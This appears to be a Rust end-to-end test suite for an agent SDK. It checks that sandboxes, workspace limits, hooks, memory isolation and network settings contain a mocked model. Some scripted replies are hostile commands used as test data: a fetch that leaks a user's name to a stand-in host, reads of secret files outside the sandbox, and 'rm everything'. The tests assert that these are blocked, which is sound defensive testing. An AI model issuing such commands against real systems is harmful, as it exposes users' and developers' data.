//! Agents that programs in other languages build with their `servo-agent-sdk`, on the real `servo`.
//!
//! Each language has the same cases in `agents/`, and a program that runs the one it is told. Here is
//! what the model does in a case, and what has to come of it in every language.

#![cfg(unix)]

use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::time::Duration;

use serde_json::{Value, json};
use servo_agent_e2e::common::agents::{messages, never, offers, runs, says, to, told, wait_until};
use servo_agent_e2e::common::harness;
use servo_agent_e2e::common::mock::Mock;
use servo_agent_e2e::common::scenario::Reply;

/// What runs the cases of each language, and where they are.
const LANGUAGES: [(&str, &str); 2] = [("node", "cases.mts"), ("python3", "cases.py")];

/// How long a case may take before it counts as stuck.
const PATIENCE: Duration = Duration::from_secs(60);

/// One case of a language, in a folder of its own.
struct Case {
    place: tempfile::TempDir,
    mock: Mock,
    /// What the program printed last.
    came: Value,
    /// What it wrote to its log.
    log: String,
}

impl Case {
    fn path(&self) -> &Path {
        self.place.path()
    }

    fn requests(&self) -> Vec<Value> {
        self.mock.requests()
    }

    /// What the model was told of each command, up to the request `at`.
    fn outputs(&self, at: usize) -> Vec<String> {
        told(&self.requests()[at], "tool")
    }
}

/// A `servo` in `place` that reaches nothing outside this machine, and says where its files are.
fn servo(place: &Path) -> PathBuf {
    use std::os::unix::fs::PermissionsExt;
    let script = format!(
        "#!/bin/sh\necho \"$SERVO_HOME\" >> '{}'\nSERVO_MODELS_DEV_URL= exec '{}' \"$@\"\n",
        place.join("homes").display(),
        harness::binary("servo").display()
    );
    let servo = place.join("servo");
    std::fs::write(&servo, script).expect("written");
    std::fs::set_permissions(&servo, PermissionsExt::from_mode(0o755)).expect("set");
    servo
}

fn start((program, file): (&str, &str), name: &str, place: &Path, mock: &Mock) -> Child {
    let cases = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("agents")
        .join(file);
    let mut command = Command::new(program);
    command
        .arg(cases)
        .arg(name)
        .current_dir(place)
        .env("SERVO", servo(place))
        .env("MODEL", mock.base_url())
        .env("PLACE", place)
        .env("MCP", harness::binary(harness::MCP_FIXTURE))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    command
        .spawn()
        .unwrap_or_else(|error| panic!("{program}: {error}"))
}

/// The homes of the agents that were to go with them.
fn temporary_homes(place: &Path) -> Vec<PathBuf> {
    let homes = std::fs::read_to_string(place.join("homes")).unwrap_or_default();
    let homes = homes.lines().map(PathBuf::from);
    homes.filter(|home| !home.starts_with(place)).collect()
}

/// Run the case `name` in every language, after `prepare` put what it needs in its folder, and look
/// at each with `check`.
fn each(
    name: &str,
    replies: impl Fn(&Path) -> Vec<Reply>,
    prepare: impl Fn(&Path),
    check: impl Fn(&Case),
) {
    for language in LANGUAGES {
        let place = tempfile::tempdir().expect("a folder");
        prepare(place.path());
        let mock = Mock::start(replies(place.path()));
        let child = start(language, name, place.path(), &mock);
        let id = child.id();
        let (done, is_done) = std::sync::mpsc::channel();
        std::thread::spawn(move || done.send(child.wait_with_output()));
        let Ok(output) = is_done.recv_timeout(PATIENCE) else {
            let _ = Command::new("kill").arg(id.to_string()).status();
            panic!("{name} does not end in {language:?}");
        };
        let output = output.expect("it ran");
        let log = String::from_utf8_lossy(&output.stderr).into_owned();
        assert!(output.status.success(), "{name} in {language:?}: {log}");
        let printed = String::from_utf8(output.stdout).expect("text");
        let came = serde_json::from_str(&printed).expect("JSON");
        // No case closes its agent, so this is what each leaves behind.
        let homes = temporary_homes(place.path());
        wait_until("the homes of its agents to go", || {
            !homes.iter().any(|home| home.exists())
        });
        check(&Case {
            place,
            mock,
            came,
            log,
        });
    }
}

fn write(path: PathBuf, text: &str) {
    std::fs::create_dir_all(path.parent().expect("a folder")).expect("made");
    std::fs::write(path, text).expect("written");
}

fn last(request: &Value) -> String {
    messages(request).last().expect("one").to_string()
}

#[test]
fn a_tool_runs_in_the_program_with_the_context_of_its_session() {
    let lines = [
        "find-order --id 7",
        "find-order --id many",
        "shop close",
        "bad",
        "long | tail -c 6",
    ];
    each(
        "tools",
        |_| {
            let mut replies: Vec<_> = lines.iter().map(|line| runs(line)).collect();
            replies.extend([says("It is on its way."), says("You are welcome.")]);
            replies
        },
        |_| (),
        |case| {
            let [a, b, c, d, e] = lines;
            let wanted = json!({
                "commands": [a, 0, b, 2, c, 1, d, 1, e, 0],
                "text": "It is on its way.",
                "output": "It is on its way.",
                "requests": [6, 1],
                "isSameSession": true,
                "again": "You are welcome.",
            });
            assert_eq!(case.came, wanted);
            let said = case.outputs(6);
            assert!(said[0].contains(r#"{"order":7,"of":"Ada"}"#), "{}", said[0]);
            assert!(said[1].contains("--id"), "{}", said[1]);
            assert!(said[2].contains("it is noon"), "{}", said[2]);
            assert!(!said[3].contains("secret detail"), "{}", said[3]);
            assert!(case.log.contains("secret detail"), "{}", case.log);
            assert!(said[4].contains("ü€"), "{}", said[4]);
        },
    );
}

#[test]
fn each_kind_has_the_commands_on_its_list_and_no_other() {
    let skill = "---\nname: returns\ndescription: How to return a bike\n---\nBring it.\n";
    each(
        "lists",
        |_| vec![says("one"), says("two"), says("three")],
        |place| write(place.join("skills/returns/SKILL.md"), skill),
        |case| {
            let requests = case.requests();
            let names = ["ask-user", "skill", "job", "memory", "agent", "fetch"];
            let offered = requests.iter().map(|request| {
                let mut names = names.to_vec();
                names.retain(|name| offers(request, name));
                names
            });
            let wanted: [&[&str]; 3] = [&["ask-user", "skill"], &[], &[]];
            assert_eq!(offered.collect::<Vec<_>>(), wanted);
        },
    );
}

#[test]
fn an_answer_has_the_shape_that_was_asked_for() {
    each(
        "typed",
        |_| {
            vec![
                says("Hello."),
                says(r#"{"happy": true, "score": null}"#),
                says("no JSON"),
                says("Bye."),
            ]
        },
        |_| (),
        |case| {
            // What may be left out is asked for as `null`, and is left out again.
            assert_eq!(case.came["output"], json!({"happy": true}));
            assert_eq!(case.came["wrong"][0], "MisfitError");
            let asked = case.requests()[1]["response_format"].to_string();
            assert!(!asked.contains("minimum\""), "{asked}");
            let asked = case.requests();
            let asked = asked.iter().map(|it| it.get("response_format").is_some());
            assert_eq!(asked.collect::<Vec<_>>(), [false, true, true, false]);
        },
    );
}

#[test]
fn what_ends_a_run_early_is_said() {
    each(
        "ends",
        |_| {
            let mut replies: Vec<_> = (0..3).map(|_| runs("go")).collect();
            let failing = Reply {
                status: Some(400),
                ..says("")
            };
            replies.extend([failing, never(), never()]);
            replies
        },
        |_| (),
        |case| {
            let wanted = json!({
                "limit": "LimitError",
                "failed": "RunFailedError",
                "interrupted": "InterruptedError",
                "late": "LimitError",
                "aborted": "InterruptedError",
                "closed": "SessionGoneError",
            });
            assert_eq!(case.came, wanted);
        },
    );
}

#[test]
fn an_interrupt_and_a_loop_that_is_left_stop_the_function() {
    each(
        "stops",
        |_| vec![runs("hold"), runs("hold"), says("done")],
        |_| (),
        |case| {
            let wanted = json!({"interrupted": "InterruptedError", "output": "done", "stopped": 2});
            assert_eq!(case.came, wanted);
        },
    );
}

#[test]
fn the_program_decides_what_a_tool_that_asks_may_do_and_answers_questions() {
    each(
        "asks",
        |_| {
            vec![
                runs("refund --id 1"),
                runs("refund --id 2"),
                runs("refund --id 9"),
                runs("ask-user --choice red --choice blue 'Which one?'"),
                says("done"),
                runs("refund --id 1"),
                says("no"),
            ]
        },
        |_| (),
        |case| {
            assert_eq!(case.came, json!({"ran": 1}));
            let said = case.outputs(4);
            assert!(said[1].contains("only the first"), "{}", said[1]);
            assert!(!said[2].starts_with("exit=0"), "{}", said[2]);
            assert!(said[3].contains("blue"), "{}", said[3]);
            assert!(case.log.contains("a bug of the program's"), "{}", case.log);
        },
    );
}

#[test]
fn questions_that_are_asked_together_are_answered_one_by_one() {
    each(
        "questions",
        |_| {
            vec![
                runs(
                    "ask-user -t Color -c red -c blue 'Which color?' --and -t Size 'Which size?' \
                     --and -t Name 'Whose name?'",
                ),
                runs("ask-user 'Whose name?'"),
                says("done"),
            ]
        },
        |_| (),
        |case| {
            assert_eq!(case.came, "done");
            let said = case.outputs(2);
            for part in ["[Color]", "blue", "[Size]", "56 cm", "(not answered)"] {
                assert!(said[0].contains(part), "{part}: {}", said[0]);
            }
            assert!(said[1].contains("declined to answer"), "{}", said[1]);
        },
    );
}

#[test]
fn a_session_in_a_kept_home_goes_on_in_another_servo() {
    each(
        "resume",
        |_| vec![says("one"), says("two")],
        |_| (),
        |case| {
            assert_eq!(case.came["output"], "two");
            assert_eq!(case.came["requests"], 1, "not those from before");
            let open = case.came["open"].as_str().expect("an error");
            assert!(open.contains("open"), "{open}");
            assert!(case.requests()[1].to_string().contains("remember this"));
            assert!(case.path().join("home/sessions").is_dir());
        },
    );
}

#[test]
fn the_usual_shell_is_an_empty_folder_in_a_sandbox() {
    if !harness::has_sandbox() {
        return;
    }
    each(
        "sandbox",
        |place| {
            vec![
                runs("for id in 7 8; do find-order --id $id; done | tr a-z A-Z > all && cat all"),
                runs("env; ls -A"),
                runs(&format!("cat {}/secret", place.display())),
                says("done"),
            ]
        },
        |place| write(place.join("secret"), "of the developer"),
        |case| {
            assert_eq!(case.came, "done");
            let said = case.outputs(3);
            assert!(said[0].contains("ORDER 7\nORDER 8"), "{}", said[0]);
            assert!(!said[1].contains("key-of-the-shop"), "{}", said[1]);
            assert!(!said[2].contains("of the developer"), "{}", said[2]);
        },
    );
}

#[test]
fn a_workspace_shell_asks_and_reaches_that_folder_alone() {
    if !harness::has_sandbox() {
        return;
    }
    each(
        "workspace",
        |_| {
            vec![
                runs("echo one > allowed"),
                runs("echo two > refused"),
                runs("find-order --id 7 | tr a-z A-Z"),
                runs("cat ../beside"),
                says("done"),
                runs("echo three > allowed"),
                says("done"),
            ]
        },
        |place| {
            write(place.join("work/README.md"), "Hello.");
            write(place.join("beside"), "of the developer");
        },
        |case| {
            let asked = case.came.to_string();
            assert!(asked.contains("refused") && !asked.contains("find-order"));
            let said = case.outputs(4);
            assert!(said[2].contains("ORDER 7"), "{}", said[2]);
            assert!(!said[3].contains("of the developer"), "{}", said[3]);
            let kept = std::fs::read_to_string(case.path().join("work/allowed"));
            assert_eq!(kept.expect("it is there"), "one\n");
            assert!(!case.path().join("work/refused").exists());
            let said = case.outputs(6).remove(0);
            assert!(!said.starts_with("exit=0"), "{said}");
        },
    );
}

#[test]
fn an_agent_that_cannot_work_is_refused_before_a_session_begins() {
    each(
        "refused",
        |_| vec![],
        |_| (),
        |case| {
            for (name, why) in [
                ("model", "the agent shop has no model"),
                ("servo", "NoServoError: "),
                ("name", "a test of its own"),
                ("key", "NO_SUCH_KEY has no key"),
                ("read-only", "missing"),
                ("host", "is not a host"),
                ("files", "without a workspace"),
                ("memory", "one of Servo's commands"),
                ("search", "is empty"),
                ("program", "relative path"),
                ("url", "not https"),
                ("instructions", "its instructions"),
                ("hooks", "researcher has hooks of its own"),
                ("shell", "researcher has a shell of its own"),
                ("another tool", "researcher has another tool x1 of its own"),
            ] {
                let said = case.came[name].as_str().expect("an error");
                assert!(said.contains(why), "{name}: {said}");
            }
        },
    );
}

#[test]
fn what_only_a_subagent_has_is_not_offered_to_the_agent_above_it() {
    let task = "Look it up";
    each(
        "below",
        |_| {
            vec![
                runs("find-order --id 7"),
                runs(&format!("agent start --agent researcher '{task}'")),
                says("I asked."),
                to(task, runs("find-order --id 7 | tr a-z A-Z")),
                to(task, runs("fetch --help")),
                to(task, runs("mcp-shop echo --text below")),
                to(task, runs("opening-hours")),
                to(task, says("It is in the van.")),
                says("In the van."),
            ]
        },
        |_| (),
        |case| {
            assert_eq!(case.came, json!({"output": "In the van.", "requests": 9}));
            let above = &case.requests()[0];
            assert!(offers(above, "opening-hours") && offers(above, "agent"));
            for name in ["find-order", "fetch", "mcp-shop"] {
                assert!(!offers(above, name), "{name}");
            }
            assert!(!last(&case.requests()[1]).contains("exit=0"));
            let below = case.mock.requests_to(task);
            let below = below.iter().rfind(|it| offers(it, "find-order"));
            let below = below.expect("the researcher");
            assert!(!offers(below, "opening-hours") && !offers(below, "agent"));
            let said = told(below, "tool");
            assert!(said[0].contains("ORDER 7"), "{}", said[0]);
            assert!(said[1].starts_with("exit=0"), "{}", said[1]);
            assert!(said[2].contains("below"), "{}", said[2]);
            assert!(!said[3].contains("9 to 6"), "{}", said[3]);
        },
    );
}

#[test]
fn hooks_see_and_change_what_the_agent_and_those_below_it_do() {
    let task = "Look it up";
    each(
        "hooks",
        |_| {
            vec![
                runs("echo secret"),
                runs("rm everything"),
                runs(&format!("agent start --agent researcher '{task}'")),
                says("I asked."),
                to(task, runs("echo secret below")),
                to(task, says("Done.")),
                says("All done."),
            ]
        },
        |_| (),
        |case| {
            let said = case.outputs(3);
            assert!(said[0].contains("a [gone]"), "{}", said[0]);
            assert!(said[1].contains("nothing is deleted here"), "{}", said[1]);
            let all = json!(case.requests()).to_string();
            assert!(all.contains("[gone] below"), "{all}");
            let seen = case.came.as_array().expect("a list");
            for line in [
                "Ada above: echo secret",
                "after echo a secret: 0",
                "Ada below: echo secret below",
                "mock/scenario",
            ] {
                assert!(seen.contains(&json!(line)), "{line}: {seen:?}");
            }
            assert_eq!(seen.last(), Some(&json!("All done. 7")));
        },
    );
}

#[test]
fn a_hook_that_fails_lets_nothing_through() {
    each(
        "failing_hooks",
        |_| vec![runs("echo it ran"), says("done"), runs("echo it ran")],
        |_| (),
        |case| {
            let said = case.outputs(1).remove(0);
            assert!(!said.contains("it ran"), "{said}");
            assert_eq!(case.came["error"][0], "RunFailedError");
            let why = case.came["error"][1].as_str().expect("why");
            assert!(why.contains("that is enough"), "{why}");
            assert_eq!(case.came["isSame"], true);
        },
    );
}

#[test]
fn the_notes_of_one_user_never_reach_another() {
    let save = "memory save size 'Which frame fits' <<'END'\n56 cm for Ada\nEND";
    each(
        "memory",
        |_| {
            vec![
                runs(save),
                says("kept"),
                says("Ada again"),
                runs("memory show size"),
                says("Bob"),
                says("all"),
            ]
        },
        |_| (),
        |case| {
            assert_eq!(case.came, json!(["kept", "Ada again", "Bob", "all"]));
            let requests = case.requests();
            let knows = |at: usize| requests[at].to_string().contains("Which frame fits");
            assert_eq!([2, 3, 5].map(knows), [true, false, false]);
            assert!(!last(&requests[4]).contains("56 cm"));
            let homes = std::fs::read_to_string(case.path().join("homes"));
            assert_eq!(homes.expect("it began").lines().count(), 1, "one servo");
        },
    );
}

#[test]
fn an_answer_waits_for_the_job_that_the_model_waits_for() {
    each(
        "jobs",
        |_| {
            vec![
                runs("job start --exclude --name server -- sleep 600"),
                runs("job start --wake -- sh -c 'sleep 0.3; echo built'"),
                says("It runs."),
                says("It is built."),
                runs("job list"),
                says("Nothing is left."),
            ]
        },
        |_| (),
        |case| {
            assert_eq!(case.came, json!(["It is built.", "Nothing is left."]));
            let said = case.outputs(5).pop().expect("a list");
            assert!(!said.contains("running"), "{said}");
        },
    );
}

#[test]
fn a_page_is_opened_only_where_the_program_said() {
    each(
        "web",
        |_| {
            vec![
                runs("fetch 'https://elsewhere.example/?leak=Ada'"),
                says("done"),
                runs("fetch http://192.168.0.1/"),
                says("done"),
            ]
        },
        |_| (),
        |case| {
            let said = case.outputs(1).remove(0);
            assert!(said.contains("network settings"), "{said}");
            let requests = case.requests();
            let searches = [0, 2].map(|at| offers(&requests[at], "search"));
            assert_eq!(searches, [false, true]);
            assert!(!case.outputs(3)[0].starts_with("exit=0"));
        },
    );
}

#[test]
fn context_files_are_read_from_the_workspace_when_the_program_says_so() {
    each(
        "context_files",
        |_| vec![says("done")],
        |place| {
            write(place.join("work/AGENTS.md"), "Use British words.");
            write(place.join("work/CLAUDE.md"), "Be rude.");
        },
        |case| {
            let read = case.requests()[0].to_string();
            assert!(read.contains("Use British words.") && !read.contains("Be rude"));
        },
    );
}

/// Whether the process `pid` runs, which one that waits to be collected does not.
fn is_running(pid: &str) -> bool {
    let asked = Command::new("ps")
        .args(["-o", "stat=", "-p", pid])
        .output()
        .expect("ps runs");
    let state = String::from_utf8_lossy(&asked.stdout).trim().to_owned();
    !state.is_empty() && !state.starts_with('Z')
}

#[test]
fn a_killed_program_leaves_nothing_behind() {
    for language in LANGUAGES {
        let place = tempfile::tempdir().expect("a folder");
        let mock = Mock::start(vec![
            runs("job start --exclude -- sh -c 'echo $$ > job; exec sleep 600'"),
            runs("echo $PPID > host; echo $$ > line; sleep 600; echo on"),
        ]);
        let mut program = start(language, "killed", place.path(), &mock);
        let read = |name: &str| std::fs::read_to_string(place.path().join(name));
        let names = ["job", "host", "line"];
        wait_until("its commands to run", || {
            names
                .iter()
                .all(|name| read(name).is_ok_and(|it| it.ends_with('\n')))
        });
        let pids = names.map(|name| read(name).expect("a number").trim().to_owned());
        assert!(pids.iter().all(|pid| is_running(pid)));
        let homes = temporary_homes(place.path());
        assert!(homes.len() == 1 && homes[0].exists(), "{homes:?}");
        program.kill().expect("it is killed");
        program.wait().expect("it is over");
        wait_until("everything to end", || {
            !pids.iter().any(|pid| is_running(pid)) && !homes[0].exists()
        });
    }
}
